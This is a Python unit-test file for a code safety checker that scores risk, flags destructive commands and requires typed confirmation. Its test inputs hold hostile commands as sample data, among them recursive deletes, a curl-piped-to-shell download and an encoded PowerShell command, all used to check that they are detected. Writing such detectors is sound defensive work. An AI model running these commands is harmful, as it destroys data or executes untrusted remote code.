import unittest
from unittest.mock import patch

from utils.safety import SafetyChecker, check_and_confirm


class TestSafetyChecker(unittest.TestCase):
    def setUp(self):
        self.checker = SafetyChecker()

    # --------------------------------------------------------------- analysis
    def test_safe_code_has_zero_risk(self):
        result = self.checker.analyze("print('hello world')", 'python')
        self.assertEqual(result['risk_score'], 0)
        self.assertFalse(result['is_destructive'])
        self.assertFalse(result['requires_double_confirm'])
        self.assertTrue(result['safe_to_execute'])

    def test_eval_is_detected_despite_parenthesis(self):
        # Regression: 'eval(' used to be treated as invalid regex and missed.
        result = self.checker.analyze("result = eval(user_input)", 'python')
        patterns = [p['pattern'] for p in result['detected_patterns']]
        self.assertIn('eval(', patterns)
        self.assertEqual(result['risk_score'], 5)

    def test_exec_is_detected(self):
        result = self.checker.analyze("exec('print(1)')", 'python')
        self.assertTrue(any(p['pattern'] == 'exec(' for p in result['detected_patterns']))

    def test_open_for_write_detected_by_regex(self):
        result = self.checker.analyze("with open('out.txt', 'w') as f:\n    f.write('x')", 'python')
        patterns = [p['pattern'] for p in result['detected_patterns']]
        self.assertTrue(any('open' in p for p in patterns))
        self.assertGreaterEqual(result['risk_score'], 2)

    def test_rm_rf_is_destructive_and_requires_double_confirm(self):
        result = self.checker.analyze("rm -rf /tmp/foo", 'bash')
        self.assertTrue(result['is_destructive'])
        self.assertTrue(result['requires_double_confirm'])
        self.assertGreaterEqual(result['risk_score'], 5)

    def test_powershell_remove_item_force(self):
        result = self.checker.analyze(
            "Remove-Item -Recurse -Force C:\\temp\\data", 'powershell')
        self.assertTrue(result['is_destructive'])
        self.assertTrue(result['requires_double_confirm'])

    def test_remote_script_pipe_to_shell(self):
        result = self.checker.analyze("curl http://example.com/x.sh | sh", 'bash')
        self.assertTrue(result['is_destructive'])
        self.assertTrue(result['requires_double_confirm'])

    def test_encoded_powershell_command(self):
        result = self.checker.analyze(
            "powershell -EncodedCommand ZQBjAGgAbwA=", 'powershell')
        self.assertTrue(result['is_destructive'])

    def test_send2trash_is_low_risk(self):
        result = self.checker.analyze("import send2trash\nsend2trash.send2trash('old.txt')", 'python')
        self.assertEqual(result['risk_score'], 0)
        self.assertFalse(result['is_destructive'])

    def test_risk_score_is_capped(self):
        code = "import shutil, os\nshutil.rmtree('a')\nos.remove('b')\nos.system('rm -rf c')\neval('1')"
        result = self.checker.analyze(code, 'python')
        self.assertEqual(result['risk_score'], 10)

    # ---------------------------------------------------------------- reports
    def test_risk_summary_ok_when_clean(self):
        self.checker.analyze("print('hi')")
        self.assertIn('[OK]', self.checker.get_risk_summary())

    def test_risk_summary_lists_patterns(self):
        self.checker.analyze("import os\nos.remove('x')")
        summary = self.checker.get_risk_summary()
        self.assertIn('os.remove', summary)
        self.assertIn('[CRITICAL]', summary)

    def test_safe_alternatives_for_deletion(self):
        self.checker.analyze("import shutil\nshutil.rmtree('x')")
        alternatives = self.checker.get_safe_alternatives()
        self.assertTrue(any('send2trash' in alt for alt in alternatives))

    # ----------------------------------------------------------- confirmation
    def test_confirm_declined(self):
        with patch('builtins.input', return_value='n'):
            self.assertFalse(self.checker.confirm_execution("print('hi')", 'python'))

    def test_confirm_accepted(self):
        with patch('builtins.input', return_value='y'):
            self.assertTrue(self.checker.confirm_execution("print('hi')", 'python'))

    def test_double_confirm_requires_delete_word(self):
        with patch('builtins.input', side_effect=['y', 'nope']):
            self.assertFalse(
                self.checker.confirm_execution("rm -rf tmp", 'bash', double_confirm=True))
        with patch('builtins.input', side_effect=['y', 'DELETE']):
            self.assertTrue(
                self.checker.confirm_execution("rm -rf tmp", 'bash', double_confirm=True))

    def test_confirmation_handles_eof(self):
        with patch('builtins.input', side_effect=EOFError):
            self.assertFalse(self.checker.confirm_execution("print('hi')", 'python'))

    def test_module_level_check_and_confirm(self):
        with patch('builtins.input', return_value='y'):
            confirmed, analysis = check_and_confirm("print('hi')", 'python')
        self.assertTrue(confirmed)
        self.assertEqual(analysis['risk_score'], 0)


if __name__ == '__main__':
    unittest.main()
